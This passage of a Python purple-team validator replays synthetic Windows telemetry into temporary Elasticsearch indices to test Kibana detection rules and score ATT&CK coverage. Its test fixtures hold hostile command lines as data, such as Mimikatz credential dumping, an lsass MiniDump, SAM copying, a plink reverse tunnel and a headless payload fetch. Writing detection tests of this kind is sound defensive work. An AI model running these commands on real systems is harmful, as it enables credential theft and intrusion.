"""Purple-Team Attack Surface Detection Validator for Jarvis Elastic SIEM.

Replays realistic raw ECS adversary telemetry (True Positives + benign True Negatives)
into ephemeral isolated indices (`winlogbeat-purple-tp-*` / `winlogbeat-purple-tn-*`)
matching `winlogbeat-*` without polluting production data streams, validates all
deployed Kibana detection rules (EQL, KQL query, threshold, new_terms, threat_match),
cross-checks live endpoint Event IDs & `_field_caps` for real-world telemetry blind spots,
tears down all ephemeral indices cleanly, and renders a MITRE ATT&CK Coverage Scorecard.
"""

from __future__ import annotations

import json
import re
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple

import httpx

from src.client import ElasticClientManager

DEFAULT_DEPLOYED_RULES_DIR = Path(__file__).resolve().parent.parent.parent / "detection-rules" / "deployed"

# Explicit ECS mappings matching Winlogbeat 8.17 + Sysmon + PowerShell Operational
EPHEMERAL_ECS_MAPPINGS: Dict[str, Any] = {
    "settings": {
        "number_of_shards": 1,
        "number_of_replicas": 0,
    },
    "mappings": {
        "properties": {
            "@timestamp": {"type": "date"},
            "event": {
                "properties": {
                    "kind": {"type": "keyword"},
                    "category": {"type": "keyword"},
                    "type": {"type": "keyword"},
                    "action": {"type": "keyword"},
                    "code": {"type": "keyword"},
                    "module": {"type": "keyword"},
                    "provider": {"type": "keyword"},
                }
            },
            "host": {
                "properties": {
                    "name": {"type": "keyword"},
                    "hostname": {"type": "keyword"},
                    "id": {"type": "keyword"},
                    "os": {
                        "properties": {
                            "type": {"type": "keyword"},
                            "family": {"type": "keyword"},
                            "platform": {"type": "keyword"},
                            "name": {"type": "keyword"},
                        }
                    },
                }
            },
            "user": {
                "properties": {
                    "id": {"type": "keyword"},
                    "name": {"type": "keyword"},
                    "domain": {"type": "keyword"},
                }
            },
            "process": {
                "properties": {
                    "entity_id": {"type": "keyword"},
                    "pid": {"type": "long"},
                    "name": {"type": "keyword"},
                    "executable": {"type": "keyword"},
                    "command_line": {
                        "type": "wildcard",
                        "fields": {"text": {"type": "text"}},
                    },
                    "args": {"type": "keyword"},
                    "pe": {
                        "properties": {
                            "original_file_name": {"type": "keyword"},
                        }
                    },
                    "code_signature": {
                        "properties": {
                            "exists": {"type": "boolean"},
                            "trusted": {"type": "boolean"},
                            "subject_name": {"type": "keyword"},
                        }
                    },
                    "parent": {
                        "properties": {
                            "entity_id": {"type": "keyword"},
                            "pid": {"type": "long"},
                            "name": {"type": "keyword"},
                            "executable": {"type": "keyword"},
                            "command_line": {"type": "wildcard"},
                            "args": {"type": "keyword"},
                        }
                    },
                }
            },
            "powershell": {
                "properties": {
                    "file": {
                        "properties": {
                            "script_block_text": {
                                "type": "text",
                                "fields": {"keyword": {"type": "keyword", "ignore_above": 2048}},
                            },
                            "script_block_id": {"type": "keyword"},
                        }
                    }
                }
            },
            "dns": {
                "properties": {
                    "question": {
                        "properties": {
                            "name": {"type": "keyword"},
                            "registered_domain": {"type": "keyword"},
                            "top_level_domain": {"type": "keyword"},
                        }
                    }
                }
            },
            "registry": {
                "properties": {
                    "path": {"type": "keyword"},
                    "value": {"type": "keyword"},
                    "data": {
                        "properties": {
                            "strings": {"type": "keyword"},
                            "type": {"type": "keyword"},
                        }
                    },
                }
            },
            "file": {
                "properties": {
                    "path": {"type": "keyword"},
                    "name": {"type": "keyword"},
                    "extension": {"type": "keyword"},
                    "directory": {"type": "keyword"},
                }
            },
            "dll": {
                "properties": {
                    "name": {"type": "keyword"},
                    "path": {"type": "keyword"},
                    "code_signature": {
                        "properties": {
                            "exists": {"type": "boolean"},
                            "trusted": {"type": "boolean"},
                        }
                    },
                }
            },
            "source": {
                "properties": {
                    "ip": {"type": "ip"},
                    "port": {"type": "long"},
                }
            },
            "destination": {
                "properties": {
                    "ip": {"type": "ip"},
                    "port": {"type": "long"},
                }
            },
            "network": {
                "properties": {
                    "transport": {"type": "keyword"},
                    "protocol": {"type": "keyword"},
                }
            },
            "tags": {"type": "keyword"},
            "purple_team": {
                "properties": {
                    "run_id": {"type": "keyword"},
                    "rule_file": {"type": "keyword"},
                    "polarity": {"type": "keyword"},
                    "bucket": {"type": "keyword"},
                }
            },
        }
    }
}


def _base_ecs_event(
    *,
    timestamp: str,
    rule_file: str,
    polarity: str,
    run_id: str,
    category: Sequence[str],
    event_type: Sequence[str],
    event_code: str,
    event_action: str = "simulated_event",
    user_id: str = "S-1-5-21-1000000000-1000000000-1000000000-1001",
    host_id: Optional[str] = None,
) -> Dict[str, Any]:
    """Construct a clean, isolated synthetic Windows ECS document for Purple-Team replay."""
    slug = rule_file.replace(".json", "")
    return {
        "@timestamp": timestamp,
        "event": {
            "kind": "event",
            "category": list(category),
            "type": list(event_type),
            "code": event_code,
            "action": event_action,
            "module": "sysmon" if event_code != "4104" else "powershell",
        },
        "host": {
            "name": "purple-team-sim",
            "hostname": "purple-team-sim",
            "id": host_id or f"sim-{polarity}-{slug}",
            "os": {
                "type": "windows",
                "family": "windows",
                "platform": "windows",
                "name": "Windows 11 Pro",
            },
        },
        "user": {
            "id": user_id,
            "name": "sim_analyst",
            "domain": "PURPLE-SIM",
        },
        "tags": ["jarvis_purple_validation", f"purple_{polarity}"],
        "purple_team": {
            "run_id": run_id,
            "rule_file": rule_file,
            "polarity": polarity,
            "bucket": f"{rule_file}:{polarity}",
        },
    }


def _build_scenario_events(
    rule_file: str,
    run_id: str,
    now_utc: datetime,
    active_cti_ip: str = "198.51.100.250",
) -> Tuple[List[Dict[str, Any]], List[Dict[str, Any]], Dict[str, Any]]:
    """Return (tp_docs, tn_docs, telemetry_requirements) for each deployed Jarvis Kibana rule."""
    ts = now_utc.isoformat()
    ts_plus_2 = (now_utc + timedelta(seconds=2)).isoformat()

    def base(pol: str, cat: Sequence[str], etype: Sequence[str], code: str, **kw: Any) -> Dict[str, Any]:
        return _base_ecs_event(
            timestamp=kw.pop("timestamp", ts),
            rule_file=rule_file,
            polarity=pol,
            run_id=run_id,
            category=cat,
            event_type=etype,
            event_code=code,
            **kw,
        )

    # ── 1. PowerShell ScriptBlock (EID 4104) KQL Rules ───────────────────────
    if rule_file == "collection_posh_audio_capture.json":
        tp = base("tp", ["process"], ["info"], "4104")
        tp["powershell"] = {"file": {"script_block_text": "Import-Module Audio; Get-MicrophoneAudio -Length 30 -Path C:\\Temp\\cap.wav"}}
        tn = base("tn", ["process"], ["info"], "4104")
        tn["powershell"] = {"file": {"script_block_text": "Get-Process | Select-Object Name, CPU | Sort-Object CPU -Descending"}}
        return [tp], [tn], {
            "required_event_codes": ["4104"],
            "required_fields": ["powershell.file.script_block_text"],
            "telemetry_hint": "Enable PowerShell ScriptBlock Logging (Event ID 4104) via GPO / Registry.",
        }

    if rule_file == "collection_posh_keylogger.json":
        tp = base("tp", ["process"], ["info"], "4104")
        tp["powershell"] = {"file": {"script_block_text": "[DllImport('user32.dll')] public static extern short GetAsyncKeyState(int vKey); Get-Keystrokes"}}
        tn = base("tn", ["process"], ["info"], "4104")
        tn["powershell"] = {"file": {"script_block_text": "Get-Service | Where-Object {$_.Status -eq 'Running'}"}}
        return [tp], [tn], {
            "required_event_codes": ["4104"],
            "required_fields": ["powershell.file.script_block_text"],
            "telemetry_hint": "Enable PowerShell ScriptBlock Logging (Event ID 4104).",
        }

    if rule_file == "collection_posh_screen_grabber.json":
        tp = base("tp", ["process"], ["info"], "4104")
        tp["powershell"] = {"file": {"script_block_text": "$bmp = New-Object System.Drawing.Bitmap(1920,1080); $g.CopyFromScreen(0,0,0,0,$bmp.Size)"}}
        tn = base("tn", ["process"], ["info"], "4104")
        tn["powershell"] = {"file": {"script_block_text": "Write-Output 'Checking display resolution via WMI'"}}
        return [tp], [tn], {
            "required_event_codes": ["4104"],
            "required_fields": ["powershell.file.script_block_text"],
            "telemetry_hint": "Enable PowerShell ScriptBlock Logging (Event ID 4104).",
        }

    if rule_file == "credential_access_mimikatz_powershell_module.json":
        tp = base("tp", ["process"], ["info"], "4104")
        tp["powershell"] = {"file": {"script_block_text": "Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\" \"lsadump::sam\"'"}}
        tn = base("tn", ["process"], ["info"], "4104")
        tn["powershell"] = {"file": {"script_block_text": "Get-LocalUser | Format-Table Name, Enabled"}}
        return [tp], [tn], {
            "required_event_codes": ["4104"],
            "required_fields": ["powershell.file.script_block_text"],
            "telemetry_hint": "Enable PowerShell ScriptBlock Logging (Event ID 4104).",
        }

    if rule_file == "credential_access_posh_invoke_ninjacopy.json":
        tp = base("tp", ["process"], ["info"], "4104")
        tp["powershell"] = {"file": {"script_block_text": "Invoke-NinjaCopy -Path C:\\Windows\\NTDS\\ntds.dit -LocalDestination C:\\Temp\\ntds.dit"}}
        tn = base("tn", ["process"], ["info"], "4104")
        tn["powershell"] = {"file": {"script_block_text": "Copy-Item C:\\Temp\\notes.txt C:\\Temp\\notes.bak"}}
        return [tp], [tn], {
            "required_event_codes": ["4104"],
            "required_fields": ["powershell.file.script_block_text"],
            "telemetry_hint": "Enable PowerShell ScriptBlock Logging (Event ID 4104).",
        }

    # ── 2. Command & Control EQL Rules ───────────────────────────────────────
    if rule_file == "command_and_control_dns_susp_tld.json":
        tp = base("tp", ["network"], ["connection", "protocol", "info"], "22")
        tp["process"] = {"name": "powershell.exe", "executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"}
        tp["dns"] = {"question": {"name": "beacon-stage2.example-c2.xyz"}}
        tn = base("tn", ["network"], ["connection", "protocol", "info"], "22")
        tn["process"] = {"name": "powershell.exe", "executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"}
        tn["dns"] = {"question": {"name": "www.microsoft.com"}}
        return [tp], [tn], {
            "required_event_codes": ["22"],
            "required_fields": ["dns.question.name", "process.name", "process.executable"],
            "telemetry_hint": "Ensure Sysmon Event ID 22 (DnsQuery) is enabled.",
        }

    if rule_file == "command_and_control_headless_browser.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "msedge.exe",
            "executable": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            "args": ["msedge.exe", "--headless", "--dump-dom", "https://198.51.100.44/payload"],
            "parent": {"name": "powershell.exe", "executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "msedge.exe",
            "executable": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            "args": ["msedge.exe", "https://www.google.com"],
            "parent": {"name": "explorer.exe", "executable": "C:\\Windows\\explorer.exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.args", "process.parent.name"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "command_and_control_outlook_home_page.json":
        tp = base("tp", ["registry"], ["change"], "13", event_action="Registry value set")
        tp["registry"] = {
            "value": "URL",
            "path": "HKCU\\SOFTWARE\\Microsoft\\Office\\16.0\\Outlook\\Webview\\Inbox\\URL",
            "data": {"strings": ["https://198.51.100.77/evil.html"]},
        }
        tn = base("tn", ["registry"], ["change"], "13", event_action="Registry value set")
        tn["registry"] = {
            "value": "Theme",
            "path": "HKCU\\SOFTWARE\\Microsoft\\Office\\16.0\\Common\\UI Theme",
            "data": {"strings": ["Dark"]},
        }
        return [tp], [tn], {
            "required_event_codes": ["13"],
            "required_fields": ["registry.path", "registry.value", "registry.data.strings"],
            "telemetry_hint": "Ensure Sysmon Event ID 13 (RegistryEvent Value Set) monitors Office/Outlook keys.",
        }

    if rule_file == "command_and_control_rdp_tunnel_plink.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "plink.exe",
            "executable": "C:\\Users\\Public\\plink.exe",
            "args": ["plink.exe", "-R", "198.51.100.88:3389", "user@198.51.100.88"],
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "ssh.exe",
            "executable": "C:\\Windows\\System32\\OpenSSH\\ssh.exe",
            "args": ["ssh.exe", "admin@10.0.0.20"],
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.args"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) logs command-line arguments.",
        }

    if rule_file == "command_and_control_remcos_rat_iocs.json":
        tp = base("tp", ["file"], ["creation"], "11")
        tp["file"] = {"path": "C:\\Users\\sim_analyst\\AppData\\Roaming\\remcos\\logs.dat", "name": "logs.dat", "extension": "dat"}
        tn = base("tn", ["file"], ["creation"], "11")
        tn["file"] = {"path": "C:\\Users\\sim_analyst\\AppData\\Roaming\\Code\\logs\\app.log", "name": "app.log", "extension": "log"}
        return [tp], [tn], {
            "required_event_codes": ["11", "13"],
            "required_fields": ["file.path", "registry.path"],
            "telemetry_hint": "Ensure Sysmon Event ID 11 (FileCreate) and Event ID 13 (RegistryEvent) are enabled.",
        }

    if rule_file == "command_and_control_rmm_netsupport_susp_path.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "client32.exe",
            "executable": "C:\\ProgramData\\SupportTool\\client32.exe",
            "pe": {"original_file_name": "client32.exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "client32.exe",
            "executable": "C:\\Program Files (x86)\\NetSupport\\NetSupport Manager\\client32.exe",
            "pe": {"original_file_name": "client32.exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.executable"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "command_and_control_tunnel_vscode.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "code.exe",
            "executable": "C:\\Users\\Public\\code.exe",
            "args": ["code.exe", "tunnel", "--accept-server-license-terms"],
            "parent": {"name": "cmd.exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "code-tunnel.exe",
            "executable": "C:\\Program Files\\Microsoft VS Code\\bin\\code-tunnel.exe",
            "args": ["code-tunnel.exe", "tunnel", "status"],
            "parent": {"name": "Code.exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.args", "process.executable"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    # ── 3. Credential Access EQL Rules ───────────────────────────────────────
    if rule_file == "credential_access_browsers_unusual_parent.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "chrome.exe",
            "executable": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            "command_line": '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --headless',
            "parent": {"name": "powershell.exe", "executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "chrome.exe",
            "executable": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            "command_line": '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --headless',
            "parent": {"name": "explorer.exe", "executable": "C:\\Windows\\explorer.exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.command_line", "process.parent.executable"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) captures parent executable & command line.",
        }

    if rule_file == "credential_access_cmdline_dump_tool.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "rundll32.exe",
            "executable": "C:\\Windows\\System32\\rundll32.exe",
            "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full",
            "args": ["rundll32.exe", "C:\\Windows\\System32\\comsvcs.dll,", "MiniDump", "624", "C:\\Temp\\lsass.dmp", "full"],
            "pe": {"original_file_name": "RUNDLL32.EXE"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "rundll32.exe",
            "executable": "C:\\Windows\\System32\\rundll32.exe",
            "command_line": "rundll32.exe shell32.dll,Control_RunDLL",
            "args": ["rundll32.exe", "shell32.dll,Control_RunDLL"],
            "pe": {"original_file_name": "RUNDLL32.EXE"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.command_line", "process.args"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "credential_access_copy_ntds_sam_volshadowcp_cmdline.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "cmd.exe",
            "executable": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\SAM C:\\Temp\\sam.hiv",
            "args": ["cmd.exe", "/c", "copy", "\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\SAM", "C:\\Temp\\sam.hiv"],
            "pe": {"original_file_name": "Cmd.Exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "cmd.exe",
            "executable": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "cmd.exe /c copy C:\\Temp\\a.txt C:\\Temp\\b.txt",
            "args": ["cmd.exe", "/c", "copy", "C:\\Temp\\a.txt", "C:\\Temp\\b.txt"],
            "pe": {"original_file_name": "Cmd.Exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.command_line", "process.args"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "credential_access_credential_dumping_msbuild.json":
        # EQL 2-event sequence correlated by process.entity_id
        eid = f"{{PURPLE-SEQ-{run_id}}}"
        tp1 = base("tp", ["process"], ["start"], "1", timestamp=ts)
        tp1["process"] = {
            "entity_id": eid,
            "name": "MSBuild.exe",
            "executable": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
            "pe": {"original_file_name": "MSBuild.exe"},
        }
        tp2 = base("tp", ["library"], ["info"], "7", timestamp=ts_plus_2)
        tp2["process"] = {
            "entity_id": eid,
            "name": "MSBuild.exe",
            "executable": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
        }
        tp2["dll"] = {"name": "vaultcli.dll", "path": "C:\\Windows\\System32\\vaultcli.dll"}

        tn1 = base("tn", ["process"], ["start"], "1", timestamp=ts)
        tn1["process"] = {
            "entity_id": f"{{PURPLE-TN-{run_id}}}",
            "name": "MSBuild.exe",
            "executable": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
            "pe": {"original_file_name": "MSBuild.exe"},
        }
        tn2 = base("tn", ["library"], ["info"], "7", timestamp=ts_plus_2)
        tn2["process"] = {"entity_id": f"{{PURPLE-TN-{run_id}}}", "name": "MSBuild.exe"}
        tn2["dll"] = {"name": "kernel32.dll", "path": "C:\\Windows\\System32\\kernel32.dll"}
        return [tp1, tp2], [tn1, tn2], {
            "required_event_codes": ["1", "7"],
            "required_fields": ["process.entity_id", "process.name", "dll.name"],
            "telemetry_hint": "Requires Sysmon Event ID 7 (ImageLoad) for MSBuild.exe loading vaultcli.dll/SAMLib.dll (often disabled in default SwiftOnSecurity Sysmon configs).",
        }

    if rule_file == "credential_access_imageload_azureadconnectauthsvc.json":
        tp = base("tp", ["library"], ["info"], "7")
        tp["process"] = {"name": "AzureADConnectAuthenticationAgentService.exe"}
        tp["dll"] = {
            "name": "evil_hook.dll",
            "path": "C:\\Users\\Public\\evil_hook.dll",
            "code_signature": {"exists": False, "trusted": False},
        }
        tn = base("tn", ["library"], ["info"], "7")
        tn["process"] = {"name": "AzureADConnectAuthenticationAgentService.exe"}
        tn["dll"] = {
            "name": "mscorlib.ni.dll",
            "path": "C:\\Windows\\assembly\\NativeImages_v4.0.30319_64\\mscorlib\\mscorlib.ni.dll",
            "code_signature": {"exists": True, "trusted": True},
        }
        return [tp], [tn], {
            "required_event_codes": ["7"],
            "required_fields": ["dll.path", "dll.code_signature.trusted", "process.name"],
            "telemetry_hint": "Requires Sysmon Event ID 7 (ImageLoad); note Azure AD Connect is only relevant if deployed in your environment.",
        }

    if rule_file == "credential_access_mimikatz_memssp_default_logs.json":
        tp = base("tp", ["file"], ["creation"], "11")
        tp["process"] = {"name": "lsass.exe"}
        tp["file"] = {"name": "mimilsa.log", "path": "C:\\Windows\\System32\\mimilsa.log", "extension": "log"}
        tn = base("tn", ["file"], ["creation"], "11")
        tn["process"] = {"name": "lsass.exe"}
        tn["file"] = {"name": "lsass_trace.etl", "path": "C:\\Windows\\System32\\LogFiles\\lsass_trace.etl", "extension": "etl"}
        return [tp], [tn], {
            "required_event_codes": ["11"],
            "required_fields": ["file.name", "process.name"],
            "telemetry_hint": "Ensure Sysmon Event ID 11 (FileCreate) monitors C:\\Windows\\System32\\.",
        }

    if rule_file == "credential_access_mod_wdigest_security_provider.json":
        tp = base("tp", ["registry"], ["change"], "13")
        tp["process"] = {"name": "reg.exe", "executable": "C:\\Windows\\System32\\reg.exe"}
        tp["registry"] = {
            "value": "UseLogonCredential",
            "path": "HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential",
            "data": {"strings": ["1"]},
        }
        tn = base("tn", ["registry"], ["change"], "13")
        tn["process"] = {"name": "reg.exe", "executable": "C:\\Windows\\System32\\reg.exe"}
        tn["registry"] = {
            "value": "UseLogonCredential",
            "path": "HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential",
            "data": {"strings": ["0"]},
        }
        return [tp], [tn], {
            "required_event_codes": ["13"],
            "required_fields": ["registry.path", "registry.value", "registry.data.strings"],
            "telemetry_hint": "Ensure Sysmon Event ID 13 (RegistryEvent) monitors SecurityProviders\\WDigest.",
        }

    if rule_file == "credential_access_relay_ntlm_auth_via_http_spoolss.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "rundll32.exe",
            "executable": "C:\\Windows\\System32\\rundll32.exe",
            "args": [
                "rundll32.exe",
                "C:\\Windows\\System32\\davclnt.dll,DavSetCookie",
                "198.51.100.55",
                "http://198.51.100.55/pipe/spoolss",
            ],
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "rundll32.exe",
            "executable": "C:\\Windows\\System32\\rundll32.exe",
            "args": ["rundll32.exe", "C:\\Windows\\System32\\davclnt.dll,DavSetCookie", "files.example.com"],
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.args"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    # ── 4. Defense Evasion / Execution / Impact / Initial Access ─────────────
    if rule_file == "defense_evasion_system_critical_proc_abnormal_file_activity.json":
        tp = base("tp", ["file"], ["creation"], "11")
        tp["process"] = {"name": "lsass.exe"}
        tp["file"] = {"path": "C:\\Windows\\Temp\\implant.dll", "name": "implant.dll", "extension": "dll"}
        tn = base("tn", ["file"], ["creation"], "11")
        tn["process"] = {"name": "lsass.exe"}
        tn["file"] = {"path": "C:\\Windows\\System32\\eac_usermode_1234.dll", "name": "eac_usermode_1234.dll", "extension": "dll"}
        return [tp], [tn], {
            "required_event_codes": ["11"],
            "required_fields": ["file.extension", "file.path", "process.name"],
            "telemetry_hint": "Ensure Sysmon Event ID 11 (FileCreate) logs .exe and .dll creation.",
        }

    if rule_file == "execution_via_hidden_shell_conhost.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "conhost.exe",
            "executable": "C:\\Windows\\System32\\conhost.exe",
            "parent": {"name": "explorer.exe", "executable": "C:\\Windows\\explorer.exe"},
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "conhost.exe",
            "executable": "C:\\Windows\\System32\\conhost.exe",
            "parent": {"name": "cmd.exe", "executable": "C:\\Windows\\System32\\cmd.exe"},
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.parent.name"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "impact_stop_process_service_threshold.json":
        # Threshold rule requires >= 10 matching events for the same host.id
        tp_docs: List[Dict[str, Any]] = []
        for idx in range(11):
            d = base("tp", ["process"], ["start"], "1", timestamp=(now_utc + timedelta(seconds=idx)).isoformat())
            d["process"] = {
                "name": "taskkill.exe",
                "executable": "C:\\Windows\\System32\\taskkill.exe",
                "args": ["taskkill.exe", "/F", "/IM", f"svc_{idx}.exe"],
                "parent": {"name": "cmd.exe"},
            }
            tp_docs.append(d)
        tn_docs: List[Dict[str, Any]] = []
        for idx in range(2):
            d = base("tn", ["process"], ["start"], "1", timestamp=(now_utc + timedelta(seconds=idx)).isoformat())
            d["process"] = {
                "name": "taskkill.exe",
                "executable": "C:\\Windows\\System32\\taskkill.exe",
                "args": ["taskkill.exe", "/F", "/IM", "notepad.exe"],
                "parent": {"name": "cmd.exe"},
            }
            tn_docs.append(d)
        return tp_docs, tn_docs, {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.args", "host.id"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled.",
        }

    if rule_file == "initial_access_exfiltration_first_time_seen_usb.json":
        tp = base("tp", ["registry"], ["change"], "13")
        tp["registry"] = {
            "value": "FriendlyName",
            "path": f"HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_PurpleSim&Prod_TestUSB\\{run_id}\\FriendlyName",
            "data": {"strings": ["PurpleSim USB Flash Drive"]},
        }
        tn = base("tn", ["registry"], ["change"], "13")
        tn["registry"] = {
            "value": "FriendlyName",
            "path": "HKLM\\SYSTEM\\CurrentControlSet\\Enum\\DISPLAY\\Default_Monitor\\FriendlyName",
            "data": {"strings": ["Generic PnP Monitor"]},
        }
        return [tp], [tn], {
            "required_event_codes": ["13"],
            "required_fields": ["registry.path", "registry.value"],
            "telemetry_hint": "Ensure Sysmon Event ID 13 monitors HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR.",
        }

    if rule_file == "initial_access_suspicious_ms_exchange_worker_child_process.json":
        tp = base("tp", ["process"], ["start"], "1")
        tp["process"] = {
            "name": "powershell.exe",
            "executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "pe": {"original_file_name": "PowerShell.EXE"},
            "parent": {
                "name": "w3wp.exe",
                "executable": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
                "args": ["w3wp.exe", "-ap", "MSExchangeOWAAppPool"],
            },
        }
        tn = base("tn", ["process"], ["start"], "1")
        tn["process"] = {
            "name": "csc.exe",
            "executable": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe",
            "parent": {
                "name": "w3wp.exe",
                "executable": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
                "args": ["w3wp.exe", "-ap", "DefaultAppPool"],
            },
        }
        return [tp], [tn], {
            "required_event_codes": ["1"],
            "required_fields": ["process.name", "process.parent.name", "process.parent.args"],
            "telemetry_hint": "Ensure Sysmon Event ID 1 (ProcessCreate) is enabled (Exchange rule is only relevant if IIS/Exchange runs).",
        }

    # ── 5. Threat Intel Indicator Match Rule ─────────────────────────────────
    if rule_file == "jarvis_threat_intel_ip_match.json":
        tp = base("tp", ["network"], ["connection"], "3")
        tp["source"] = {"ip": "10.0.0.15", "port": 51234}
        tp["destination"] = {"ip": active_cti_ip, "port": 443}
        tp["network"] = {"transport": "tcp"}
        tn = base("tn", ["network"], ["connection"], "3")
        tn["source"] = {"ip": "10.0.0.15", "port": 51235}
        tn["destination"] = {"ip": "203.0.113.99", "port": 443}
        tn["network"] = {"transport": "tcp"}
        return [tp], [tn], {
            "required_event_codes": ["3"],
            "required_fields": ["source.ip", "destination.ip"],
            "telemetry_hint": "Requires Sysmon EID 3 / UniFi / Linux network telemetry + active IOCs in logs-threat_intel.indicators-*.",
        }

    raise ValueError(f"No Purple-Team scenario defined for rule file: {rule_file}")


def kql_to_lucene_query_string(kql: str) -> str:
    """Convert standard Kibana KQL boolean operators (`and`/`or`/`not`) to Lucene uppercase for ES query_string."""
    text = (kql or "").replace("\r\n", " ").replace("\n", " ")
    # Only replace boolean keywords outside double-quoted strings
    tokens = re.split(r'("(?:[^"\\]|\\.)*")', text)
    out: List[str] = []
    for idx, tok in enumerate(tokens):
        if idx % 2 == 1:
            out.append(tok)
        else:
            t = re.sub(r"\band\b", "AND", tok)
            t = re.sub(r"\bor\b", "OR", t)
            t = re.sub(r"\bnot\b", "NOT", t)
            out.append(t)
    return "".join(out).strip()


def extract_mitre_summary(rule_json: Dict[str, Any]) -> Tuple[str, str]:
    """Extract primary MITRE ATT&CK Tactic and Technique ID(s) from a deployed Kibana rule JSON."""
    tactics: List[str] = []
    techniques: List[str] = []
    for th in rule_json.get("threat", []) or []:
        t_name = (th.get("tactic") or {}).get("name")
        if t_name and t_name not in tactics:
            tactics.append(t_name)
        for tech in th.get("technique", []) or []:
            tid = tech.get("id")
            if tid and tid not in techniques:
                techniques.append(tid)
    return (", ".join(tactics) or "Unmapped", ", ".join(techniques) or "N/A")


class PurpleTeamDetectionValidator:
    """Orchestrates isolated ECS replay, multi-engine rule validation, telemetry reality checks, and cleanup."""

    def __init__(
        self,
        es_manager: Optional[ElasticClientManager] = None,
        rules_dir: Optional[Path] = None,
    ):
